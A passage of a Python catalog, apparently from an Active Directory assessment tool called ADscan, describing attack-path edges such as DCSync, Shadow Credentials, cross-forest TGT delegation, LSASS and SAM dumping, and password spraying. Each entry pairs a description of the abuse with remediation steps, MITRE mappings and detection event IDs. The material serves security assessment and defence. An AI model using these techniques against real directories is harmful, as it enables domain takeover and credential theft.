            "principal can delegate to onto the target computer, then abuse "
            "constrained delegation (S4U) with protocol transition to mint a "
            "service ticket against the target as a privileged user"
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Remove servicePrincipalName-write (WriteSPN / GenericWrite / GenericAll "
            "/ WriteDacl / Owns) on computer objects from non-privileged principals. "
            "Remove unnecessary constrained-delegation (msDS-AllowedToDelegateTo) and "
            "TrustedToAuthForDelegation from the source principal, or add it to "
            "Protected Users. Any one of these closes this avenue."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        detection_event_ids=("4769", "5136"),
        bh_native=False,
        bh_cypher_names=("SPNJack",),
        is_acl_edge=False,
        requires_execution_context=True,
        execution_target_access_requirement="computer_reachable",
        source_context_requirement="user_credentials",
    ),
    _entry(
        "crossorgtgtdelegation",
        support_kind="supported",
        support_reason=(
            "Cross-forest Kerberos TGT-delegation escalation. The forest trust "
            "carries the CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION attribute, so a "
            "principal authenticating from the trusted forest leaves a forwardable "
            "ticket-granting ticket that crosses the trust boundary. From a "
            "compromised trusted forest, ADscan coerces a trusting-forest domain "
            "controller to authenticate to a service whose key it holds, captures "
            "the forwarded ticket-granting ticket, and replicates the trusting "
            "forest as that domain controller, collapsing the boundary between "
            "the two forests."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="medium",
        category="trust",
        description=(
            "Escalate across a forest trust into the trusting forest by abusing "
            "cross-organization Kerberos TGT delegation: a forwardable ticket-"
            "granting ticket from the trusting forest is delegated across the trust "
            "boundary and can be captured from a compromised trusted forest"
        ),
        vuln_key="trust_tgt_delegation_enabled",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Disable TGT delegation on the forest trust so ticket-granting tickets "
            "are no longer forwarded across the forest boundary, unless a documented "
            "application explicitly requires cross-forest delegation. Confirm the "
            "trust's delegation state with the RSAT ActiveDirectory module "
            "(Get-ADTrust), and where cross-boundary delegation is genuinely needed, "
            "migrate to constrained or resource-based constrained delegation scoped "
            "to specific services. Add Domain Controllers and Tier-0 accounts on "
            "both forests to the Protected Users group so their tickets are never "
            "forwardable regardless of the trust setting."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        detection_event_ids=("4769", "4768", "5136", "5137"),
        bh_native=False,
        bh_cypher_names=("CrossOrgTgtDelegation",),
        is_acl_edge=False,
        # The exposure is OBSERVED from the trust attribute (so it is a finding
        # regardless of execution) AND executable: the coerce→capture→replicate
        # chain is wired through the attack-path executor.
        finding_basis="observed_configuration",
        source_context_requirement="user_credentials",
        narrative_template=(
            "{source} trusts {target} across a forest trust that forwards Kerberos "
            "ticket-granting tickets ({relation}). Because the trust re-enables "
            "cross-organization TGT delegation, a compromise of {target} can capture "
            "a forwarded ticket-granting ticket for a privileged account and use it "
            "to reach into {source}, collapsing the boundary between the two forests."
        ),
        short_narrative_template=(
            "The forest trust forwards Kerberos TGTs, so a compromise of {target} can escalate into {source}."
        ),
    ),
    _entry(
        "raisechild",
        support_kind="supported",
        support_reason=(
            "Same-forest child-to-parent escalation. Every child domain shares the "
            "forest trust key with its parent, so a compromise of the child domain "
            "yields the material to forge an inter-realm ticket-granting ticket that "
            "injects the forest-root privileged group's SID history. ADscan uses the "
            "child's own replicated trust key to forge that ticket and replicate the "
            "parent (forest root) as an Enterprise Admin. The forest is one trust "
            "boundary, so owning any child domain owns the whole forest."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="medium",
        category="trust",
        description=(
            "Escalate from a compromised child domain to the forest root by forging "
            "an inter-realm ticket carrying the forest-root privileged SID history, "
            "using the shared forest trust key"
        ),
        vuln_key="raise_child_forest_root",
        source_tier_gated=False,
        remediation_complexity="high",
        remediation_effort=(
            "Treat every domain in the forest as a single Tier-0 security boundary: "
            "a child domain compromise is a forest compromise, so it cannot be fixed "
            "by a per-domain control. Enable SID filtering / quarantine only on "
            "EXTERNAL trusts (it cannot be applied to intra-forest trusts), confirm "
            "trust state with the RSAT ActiveDirectory module (Get-ADTrust), and "
            "restrict who can administer each child domain to the same standard as "
            "the forest root. Where domains hold genuinely separate security "
            "requirements, place them in SEPARATE forests rather than child domains."
        ),
        can_fully_mitigate=False,
        mitre_technique_id="T1134.005",
        mitre_technique_name="Access Token Manipulation: SID-History Injection",
        detection_event_ids=("4769", "4768"),
        bh_native=False,
        bh_cypher_names=("RaiseChild",),
        is_acl_edge=False,
        finding_basis="observed_configuration",
        source_context_requirement="user_credentials",
        narrative_template=(
            "{source} is a child domain of {target} in the same forest ({relation}). "
            "Because every child shares the forest trust key with its parent, a "
            "compromise of {source} can forge an inter-realm ticket with the forest "
            "root's privileged SID history and take over {target} as an Enterprise "
            "Admin: the forest is one security boundary."
        ),
        short_narrative_template=(
            "Child domain {source} shares the forest trust key with {target}, so a compromise of it reaches the forest root."
        ),
    ),
    _entry(
        "writelogonscript",
        support_kind="supported",
        support_reason=(
            "Discovered via LDAP ACL analysis with prerequisite validation against "
            "NETLOGON share/path access"
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="acl_ace",
        description="Write the user's logon script path to attacker-controlled content",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove write access to the scriptPath attribute for non-privileged principals. "
            "Audit user objects for unexpected logon scripts and restrict writable SMB shares "
            "that could host malicious script content."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136", "5145", "4723", "4724"),
        is_acl_edge=True,
    ),
    _entry(
        "managerodcprp",
        support_kind="context",
        support_reason=(
            "Contextual delegated RODC PRP-control edge discovered via LDAP ACL analysis; "
            "not executed directly"
        ),
        compromise_semantics="context_only",
        compromise_effort="none",
        category="acl_ace",
        description="Modify the RODC password-replication policy on the RODC computer object",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove delegated write access to msDS-RevealOnDemandGroup and "
            "msDS-NeverRevealGroup from non-privileged principals. Review RODC "
            "delegation groups for unnecessary membership."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136", "4662"),
        is_acl_edge=True,
    ),
    _entry(
        "writesmbpath",
        support_kind="context",
        support_reason=(
            "Contextual staging capability discovered via SMB ACL analysis; "
            "not a standalone executable attack step"
        ),
        compromise_semantics="context_only",
        compromise_effort="none",
        category="acl_ace",
        description="Theoretical write access to an SMB share/path that can host attack payloads",
        remediation_complexity="low",
        remediation_effort=(
            "Remove write permissions from non-privileged principals on sensitive SMB paths such as "
            "NETLOGON and SYSVOL. Restrict payload staging locations to tightly controlled admins only."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1105",
        mitre_technique_name="Ingress Tool Transfer",
        detection_event_ids=("5145",),
    ),
    _entry(
        "addkeycredentiallink",
        support_kind="supported",
        support_reason=(
            "Shadow Credentials: write msDS-KeyCredentialLink on the target "
            "(computer or user), then PKINIT with the minted self-signed "
            "certificate to recover the target's NT hash / TGT. Fully native; the "
            "KeyCredentialLink is removed afterwards and the change recorded in "
            "the environment-change ledger. No offline crack."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="acl_ace",
        description="Write msDS-KeyCredentialLink to add shadow credentials",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="low",
        remediation_effort=(
            "Remove write access to the msDS-KeyCredentialLink attribute for non-privileged principals. "
            "Prevents Shadow Credentials / PKINIT abuse."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("5136",),
        bh_native=True,
        bh_cypher_names=("AddKeyCredentialLink",),
        is_acl_edge=True,
    ),
    _entry(
        "allextendedrights",
        support_kind="supported",
        support_reason=(
            "All extended (control-access) rights over the target. Reduces to the "
            "one concrete abuse the object's extended rights confer, by object "
            "class: a user → force-change its password; a domain → replicate its "
            "secrets (DCSync); a computer → read its LAPS local-admin password. "
            "It does NOT grant attribute writes (no Shadow Credentials) or reads "
            "(no gMSA password)."
        ),
        category="acl_ace",
        description="Broad extended rights over directory object",
        vuln_key="excessive_cross_tier_rights",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Audit and remove AllExtendedRights grants from non-privileged principals. "
            "Replace with specific extended rights delegations only."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        detection_event_ids=("4662", "4723", "4724"),
        bh_native=True,
        bh_cypher_names=("AllExtendedRights",),
        is_acl_edge=True,
    ),
    # ── Credential access ───────────────────────────────────────────────────
    _entry(
        "dcsync",
        support_kind="supported",
        support_reason="ACL/ACE abuse / post-exploitation (DCSync)",
        # DCSync replicates the domain's secrets (every account's hash/AES keys,
        # including machine accounts), so it PRODUCES a credential-recovered
        # context for the next edge — e.g. a cross-forest TGT-delegation step that
        # decrypts with the trusted DC's machine key held from this DCSync. Without
        # this the credential-context guard prunes ``DCSync -> CrossOrgTgtDelegation``
        # (DCSync defaulted to providing "none", blocking the chain).
        compromise_semantics="credential_access_only",
        category="credential_access",
        description="Replicate AD secrets remotely from domain controller",
        vuln_key="dcsync",
        source_tier_gated=True,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove GetChanges (DS-Replication-Get-Changes) and GetChangesAll "
            "(DS-Replication-Get-Changes-All) permissions on the domain naming "
            "context object from every principal other than the domain "
            "controllers and the built-in Administrators, Domain Admins and "
            "Enterprise Admins groups."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.006",
        mitre_technique_name="OS Credential Dumping: DCSync",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("DCSync",),
        is_acl_edge=True,
    ),
    _entry(
        "getchanges",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan (partial DCSync right)",
        category="credential_access",
        description="Partial replication right; combined with GetChangesAll enables DCSync",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove DS-Replication-Get-Changes permission from non-DC accounts on the domain object."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.006",
        mitre_technique_name="OS Credential Dumping: DCSync",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("GetChanges",),
        is_acl_edge=True,
    ),
    _entry(
        "getchangesall",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan (partial DCSync right)",
        category="credential_access",
        description="Extended replication right; combined with GetChanges enables DCSync",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove DS-Replication-Get-Changes-All permission from non-DC accounts on the domain object."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.006",
        mitre_technique_name="OS Credential Dumping: DCSync",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("GetChangesAll",),
        is_acl_edge=True,
    ),
    _entry(
        "getchangesinfilteredset",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan (supplemental DCSync right)",
        category="credential_access",
        description="Replication right over filtered attribute set data",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove DS-Replication-Get-Changes-In-Filtered-Set permission from non-DC accounts "
            "on the domain object."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.006",
        mitre_technique_name="OS Credential Dumping: DCSync",
        detection_event_ids=("4662",),
        bh_native=True,
        bh_cypher_names=("GetChangesInFilteredSet",),
        is_acl_edge=True,
    ),
    _entry(
        "dumplsa",
        support_kind="supported",
        support_reason="Extracts cached secrets from the LSA store on the compromised host.",
        compromise_semantics="direct_target_compromise",
        source_context_requirement="local_admin_session",
        category="credential_access",
        description="Credential extraction from LSA secrets",
        remediation_complexity="medium",
        remediation_effort=(
            "Restrict local admin / SYSTEM access to the host: LSA secrets live in the "
            "HKLM\\SECURITY registry hive, so any SYSTEM-level principal can read them and "
            "RunAsPPL/LSA Protection does NOT apply here (it guards LSASS process memory, not "
            "the registry). Devalue what is stored: use gMSA instead of privileged service "
            "accounts, lower cached logons (CachedLogonsCount), and rotate machine/service/krbtgt "
            "secrets after suspected compromise; disable Remote Registry where it is not needed. "
            "The read itself cannot be fully prevented, so detection is essential: audit reg "
            "save/export of HKLM\\SECURITY and object access to HKLM\\SECURITY\\Policy\\Secrets, "
            "and deploy EDR credential-dump detection."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.004",
        mitre_technique_name="OS Credential Dumping: LSA Secrets",
        detection_event_ids=("4663", "4688", "4656"),
        bh_cypher_names=("DumpLSA",),
    ),
    _entry(
        "dumpdpapi",
        support_kind="supported",
        support_reason="Decrypts DPAPI-protected credentials stored on the compromised host.",
        compromise_semantics="direct_target_compromise",
        # ADscan reads the DPAPI masterkeys off the host's ADMIN$ share and needs
        # the DPAPI_SYSTEM key to decrypt machine masterkeys — both require an
        # admin session on the source host. This must match dumplsa/dumplsass so
        # a prior access edge only carries into it when it granted local admin
        # (SQLAccess, which is a DB session, must NOT satisfy it).
        source_context_requirement="local_admin_session",
        category="credential_access",
        description="Credential extraction from DPAPI-protected material",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove unnecessary local admin access. "
            "Minimize use of DPAPI-protected credentials on servers. "
            "Enable EDR-based detection for DPAPI abuse."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1555.004",
        mitre_technique_name="Credentials from Password Stores: Windows Credential Manager",
        # 4663: the profile files read on the host; 4624 / 5145: the admin SMB
        # session and the share objects it opens. 4662: with domain-admin rights
        # it also reads the domain DPAPI backup key from the DC over LSARPC
        # (cli/dumps.py, dpapi_native_dump._try_backup_key). 4768 / 4771: each
        # recovered domain password is verified by requesting a ticket as its
        # account (dpapi_credential_processor), a wrong candidate failing
        # pre-authentication (the full sign-in set, change_kind_events.SIGN_IN_EVENT_IDS).
        detection_event_ids=("4663", "4624", "4625", "5145", "4662", "4768", "4771"),
        bh_cypher_names=("DumpDPAPI",),
    ),
    _entry(
        "dumpsam",
        support_kind="supported",
        support_reason=(
            "Reads the SAM and SYSTEM registry hives on the compromised host and parses "
            "the local account password hashes out of them."
        ),
        # LATERAL-credential follow-up (see
        # ``services/post_exploitation/access_followups.py``): the recovered
        # material belongs to the host's LOCAL accounts, a DIFFERENT principal
        # from the host machine account, so this does not "become" the host.
        compromise_semantics="direct_target_compromise",
        # Reading HKLM\SAM requires an administrator (SYSTEM) session on the host,
        # exactly like its dumplsa / dumplsass / dumpdpapi siblings. Stated
        # explicitly because the module default is ``user_credentials``, which
        # would let a user-level prior session (CanRDP / CanPSRemote) wrongly
        # satisfy the carry-forward requirement and offer a dump that cannot run.
        source_context_requirement="local_admin_session",
        category="credential_access",
        description="Local account hash extraction from the SAM database",
        remediation_complexity="medium",
        remediation_effort=(
            "Stop local account hashes from being reusable across hosts: enforce unique "
            "local administrator passwords with Windows LAPS so one recovered hash opens "
            "one machine, and set the UAC remote-restriction policy "
            "(LocalAccountTokenFilterPolicy left at its default) so local accounts cannot "
            "authenticate remotely at all. Disable or rename unused local accounts and "
            "leave the built-in Administrator disabled where it is not required. The read "
            "itself cannot be fully prevented from a SYSTEM session, so restrict local "
            "admin rights, disable Remote Registry where it is not needed, and audit "
            "object access to the SAM and SYSTEM registry hives."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.002",
        mitre_technique_name="OS Credential Dumping: Security Account Manager",
        detection_event_ids=("4663", "4656", "4688"),
        bh_cypher_names=("DumpSAM",),
    ),
    _entry(
        "dumplsass",
        support_kind="supported",
        support_reason=(
            "Captures an LSASS process memory image on the compromised host and parses "
            "the cached credentials out of it. The dump method adapts to the host's "
            "protection level (including PPL/LSA Protection bypass where present)."
        ),
        compromise_semantics="direct_target_compromise",
        source_context_requirement="local_admin_session",
        category="credential_access",
        description="Credential extraction from LSASS memory",
        remediation_complexity="medium",
        remediation_effort=(
            "Enable Credential Guard. Enable LSA Protection (RunAsPPL). "
            "Deploy EDR with LSASS dump detection and blocking."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.001",
        mitre_technique_name="OS Credential Dumping: LSASS Memory",
        detection_event_ids=("4656", "4663", "5145"),
        bh_cypher_names=("DumpLSASS",),
    ),
    _entry(
        "scheduledtask",
        support_kind="supported",
        support_reason=(
            "Registers a Task Scheduler task whose principal is the logged-on user's "
            "interactive session and runs the privileged-account plan as that user "
            "(services/exploitation/hassession_native.py). The step has its own "
            "executor in the attack-path runner; the HasSession step before it only "
            "proves the session and the local administrator right it needs."
        ),
        # Session-impersonation follow-up unlocked by HasSession. "Becomes" the
        # session user (you run code AS them) → direct_target_compromise. Requires
        # local-admin on the host (to register a task as another principal), which
        # the preceding HasSession arrival provides → local_admin_session.
        compromise_semantics="direct_target_compromise",
        source_context_requirement="local_admin_session",
        category="privilege",
        description=(
            "Impersonate a logged-on user by registering a scheduled task whose "
            "principal is that user's interactive logon session"
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Restrict Domain Admin logons to Tier 0 assets only (PAW/ESAE). "
            "Prohibit privileged logons on member servers/workstations and monitor "
            "Task Scheduler task registration (Event ID 4698) on tier-zero-adjacent hosts."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1053.005",
        mitre_technique_name="Scheduled Task/Job: Scheduled Task",
        # 4720 / 4728: the domain account and its Domain Admins membership, made
        # only when the session user already administers the domain. No 4732:
        # the step never adds to a host's local Administrators.
        detection_event_ids=("4698", "4624", "4672", "4720", "4663", "4728"),
        bh_cypher_names=("ScheduledTask",),
    ),
    # ── Coercion ─────────────────────────────────────────────────────────────
    _entry(
        "dfscoerce",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        source_context_requirement="none",
        category="coercion",
        description="Coerce machine authentication via DFS endpoint behavior",
        vuln_key="dfscoerce",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Block MS-DFSNM RPC calls to DCs via firewall. "
            "Enable EPA on target services (LDAP, ADCS) to prevent relay. "
            "Apply available patches for DFS-R coercion."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1187",
        mitre_technique_name="Forced Authentication",
        detection_event_ids=("4624", "5145"),
        bh_cypher_names=("DFSCoerce",),
    ),
    _entry(
        "petitpotam",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        source_context_requirement="none",
        category="coercion",
        description="MS-EFSRPC coercion path (PetitPotam)",
        vuln_key="petitpotam",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Apply CVE-2021-36942 patch. Enable EPA on AD CS HTTP endpoints. "
            "Disable EFS RPC on DCs where not required. "
            "Enable LDAP signing and channel binding."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1187",
        mitre_technique_name="Forced Authentication",
        detection_event_ids=("4624", "5145"),
        bh_cypher_names=("PetitPotam",),
    ),
    _entry(
        "printerbug",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        source_context_requirement="none",
        category="coercion",
        description="Spooler coercion path (PrinterBug)",
        vuln_key="printerbug",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Disable the Print Spooler service on all DCs and servers that do not require it. "
            "May break networked printing from DCs. Evaluate impact before applying."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1187",
        mitre_technique_name="Forced Authentication",
        detection_event_ids=("4624", "5145"),
        bh_cypher_names=("PrinterBug",),
    ),
    # ── Entry vectors ────────────────────────────────────────────────────────
    _entry(
        "ldapanonymousbind",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        # An anonymous bind is the point: no credentials at all.
        source_context_requirement="none",
        category="entry_vector",
        description="Anonymous LDAP bind entry vector",
        remediation_complexity="low",
        remediation_effort=(
            "Disable anonymous LDAP binds and restrict Anonymous Logon read access "
            "to directory objects and attributes."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1087.002",
        mitre_technique_name="Account Discovery: Domain Account",
        detection_event_ids=NO_NATIVE_EVENT_TELEMETRY,
        bh_cypher_names=("LDAPAnonymousBind",),
    ),
    _entry(
        "passwordspray",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Executable via built-in password spraying workflows",
        compromise_semantics="direct_target_compromise",
        compromise_effort="medium",
        category="entry_vector",
        description="Password spraying entry vector",
        remediation_complexity="medium",
        remediation_effort=(
            "Enforce strong password policies and account lockout thresholds. "
            "Enable MFA on all externally-accessible services. Monitor for spray patterns."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1110.003",
        mitre_technique_name="Brute Force: Password Spraying",
        detection_event_ids=("4625", "4771", "4624", "4768"),
        bh_cypher_names=("PasswordSpray",),
    ),
    _entry(
        "useraspass",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Executable via built-in username-as-password spraying workflows",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Username-as-password entry vector",
        remediation_complexity="medium",
        remediation_effort=(
            "Prevent predictable password choices that mirror usernames or account names. "
            "Enforce strong password policies, MFA, and monitor for spray patterns."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1110.003",
        mitre_technique_name="Brute Force: Password Spraying",
        detection_event_ids=("4625", "4771", "4624", "4768"),
        bh_cypher_names=("UserAsPass",),
    ),
    _entry(
        "blankpassword",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Executable via built-in blank-password validation workflow",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Blank-password entry vector",
        remediation_complexity="low",
        remediation_effort=(
            "Disable blank passwords for all domain accounts and enforce password policy "
            "validation during provisioning and account review."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1110.001",
        mitre_technique_name="Brute Force: Password Guessing",
        detection_event_ids=("4625", "4771", "4624", "4768"),
        bh_cypher_names=("BlankPassword",),
    ),
    _entry(
        "computerpre2k",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Executable via built-in pre2k computer-account validation workflow",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Pre2k computer-account password entry vector",
        remediation_complexity="medium",
        remediation_effort=(
            "Rotate computer account passwords, remove legacy pre-Windows 2000 style secrets, "
            "and review machine-account provisioning for predictable host-based passwords."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1110.003",
        mitre_technique_name="Brute Force: Password Spraying",
        detection_event_ids=("4625", "4771", "4624", "4768"),
        bh_cypher_names=("ComputerPre2k",),
    ),
    _entry(
        "passwordinshare",
        support_kind="supported",
        support_reason=(
            "ADscan finds a credential stored in a file on a readable share and "
            "confirms it is a working login for the account. Inside a route the "
            "confirmed credential is reused, or the stored value is verified again."
        ),
        producer_proven="the share content review",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Credentials discovered in SMB share content",
        remediation_complexity="low",
        remediation_effort=(
            "Scan SMB shares for credentials and remove them. "
            "Rotate any discovered credentials immediately."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1552.001",
        mitre_technique_name="Unsecured Credentials: Credentials In Files",
        # Reading credentials out of share content is seen the way every other
        # share access in this catalog is seen (ReadShare, FullControlShare):
        # 5140 records the connection to the share and 5145 the file-level
        # access, which carries the relative path of the file that held them.
        # Confirming the recovered credential is a sign-in (4624 / 4625 over
        # NTLM, 4768 / 4771 over Kerberos).
        detection_event_ids=("5140", "5145", "4624", "4625", "4768", "4771"),
        bh_cypher_names=("PasswordInShare",),
    ),
    _entry(
        "passwordinfile",
        support_kind="supported",
        support_reason=(
            "ADscan finds a credential stored in a file on a host it can read and "
            "confirms it is a working login for the account. Inside a route the "
            "confirmed credential is reused, or the stored value is verified again."
        ),
        producer_proven="the host file review",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Credentials discovered in host filesystem artifacts after service access",
        remediation_complexity="low",
        remediation_effort=(
            "Scan host filesystem artifacts and backups for credentials, remove embedded secrets, "
            "and rotate any exposed accounts immediately."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1552.001",
        mitre_technique_name="Unsecured Credentials: Credentials In Files",
        # Host filesystem artifacts, so the same object-access pair the
        # credential dumps are hunted on (DumpLSA, DumpDPAPI): 4656 for the
        # handle request and 4663 for the read, both subject to object-access
        # auditing on the file, plus 5145 when the artifact is reached over an
        # administrative share rather than locally. Confirming the recovered
        # credential is a sign-in (4624 / 4625, 4768 / 4771).
        detection_event_ids=("4656", "4663", "5145", "4624", "4625", "4768", "4771"),
        bh_cypher_names=("PasswordInFile",),
    ),
    _entry(
        "gpppassword",
        support_kind="supported",
        support_reason=(
            "ADscan recovers a password stored in Group Policy Preferences on the "
            "domain's policy share and confirms it is a working login for the account. "
            "Inside a route the confirmed credential is reused, or the stored value is "
            "verified again."
        ),
        producer_proven="the Group Policy credential review",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Credentials recovered from Group Policy Preferences artifacts",
        remediation_complexity="low",
        remediation_effort=(
            "Remove GPP XML files containing cpassword fields from SYSVOL. "
            "Apply MS14-025 (KB2962486) to prevent new GPP password creation."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1552.006",
        mitre_technique_name="Unsecured Credentials: Group Policy Preferences",
        # The cpassword is read out of SYSVOL, which is a share on the domain
        # controller, so it is the share-access pair: 5140 for the SYSVOL
        # connection and 5145 for the access to the Preferences XML, whose
        # relative path the event names.
        detection_event_ids=("5140", "5145", "4624", "4625", "4768", "4771"),
        bh_cypher_names=("GPPPassword",),
    ),
    # ── Share access ────────────────────────────────────────────────────────
    _entry(
        "ReadShare",
        support_kind="supported",
        support_reason="Principal has GENERIC_READ on a network share, can access share contents",
        compromise_semantics="access_capability_only",
        compromise_effort="low",
        category="credential_access",
        description="Principal has read access to a network SMB share",
        remediation_complexity="low",
        remediation_effort=(
            "Review share permissions and restrict read access to required accounts only. "
            "Remove broad groups such as Everyone or Authenticated Users from share ACLs."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1039",
        mitre_technique_name="Data from Network Shared Drive",
        detection_event_ids=("5140", "4624", "4625", "4768", "4771"),
        bh_cypher_names=("ReadShare",),
    ),
    _entry(
        "WriteShare",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (GENERIC_WRITE on a share, derived from the "
            "share and NTFS permissions, never from a test write). Not executed "
            "as an attack-path step."
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="low",
        category="lateral_movement",
        description="Principal has write access to a network SMB share",
        remediation_complexity="low",
        remediation_effort=(
            "Restrict write permissions on shares to accounts that genuinely require it. "
            "Enable share auditing (Event ID 5145) to monitor writes."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1570",
        mitre_technique_name="Lateral Tool Transfer",
        detection_event_ids=("5145",),
        bh_cypher_names=("WriteShare",),
    ),
    _entry(
        "FullControlShare",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (GENERIC_ALL on a share, derived from the "
            "share and NTFS permissions, never from a test write). Not executed "
            "as an attack-path step."
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="low",
        category="lateral_movement",
        description="Principal has full control over a network SMB share",
        remediation_complexity="low",
        remediation_effort=(
            "Remove FullControl share permissions from non-admin accounts. "
            "Apply least-privilege share ACLs and audit with Event ID 5140/5145."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1570",
        mitre_technique_name="Lateral Tool Transfer",
        detection_event_ids=("5140", "5145"),
        bh_cypher_names=("FullControlShare",),
    ),
    _entry(
        "userdescription",
        support_kind="supported",
        support_reason=(
            "ADscan reads the description and info attributes of directory accounts "
            "over LDAP and recovers any plaintext credential stored there, then "
            "verifies it against the domain to confirm a working login."
        ),
        producer_proven="the directory description review",
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="entry_vector",
        description="Credentials recovered from LDAP user description fields",
        remediation_complexity="low",
        remediation_effort=(
            "Audit and clear credentials stored in user Description or info attributes in AD. "
            "Rotate any discovered credentials immediately."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1552",
        mitre_technique_name="Unsecured Credentials",
        detection_event_ids=("4662", "4624", "4625", "4768", "4771"),
        bh_cypher_names=("UserDescription",),
    ),
    # ── NTLMv1 coerce→relay attack steps (sub-project #3) ─────────────────────
    # Surface marker: NTLMv1 enabled on a Computer. A finding on its own,
    # regardless of relay viability. Template: a context-only surface like the
    # CVE-scanner enablers. Not executed directly (the relay edges are).
    _entry(
        "Ntlmv1Enabled",
        support_kind="context",
        support_reason=(
            "NTLMv1 authentication is enabled on this host. Its challenge/response "
            "is trivially crackable and relayable; a discovered misconfiguration."
        ),
        compromise_semantics="context_only",
        compromise_effort="none",
        category="ntlm",
        description=(
            "NTLMv1 authentication enabled on the host (LmCompatibilityLevel < 3). "
            "The host's NTLMv1 response can be coerced and relayed or cracked to a "
            "machine NT hash."
        ),
        vuln_key="ntlmv1_enabled",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Disable NTLMv1 by setting LmCompatibilityLevel to 3 or higher via GPO "
            "(Network security: LAN Manager authentication level → "
            "'Send NTLMv2 response only. Refuse LM & NTLM')."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1556",
        mitre_technique_name="Modify Authentication Process",
        detection_event_ids=("4624",),
        bh_native=False,
        bh_cypher_names=("Ntlmv1Enabled",),
        remediation_steps=(
            "Audit LmCompatibilityLevel across the estate "
            "(reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa /v LmCompatibilityLevel).",
            "Set 'Network security: LAN Manager authentication level' to "
            "'Send NTLMv2 response only. Refuse LM & NTLM' via GPO.",
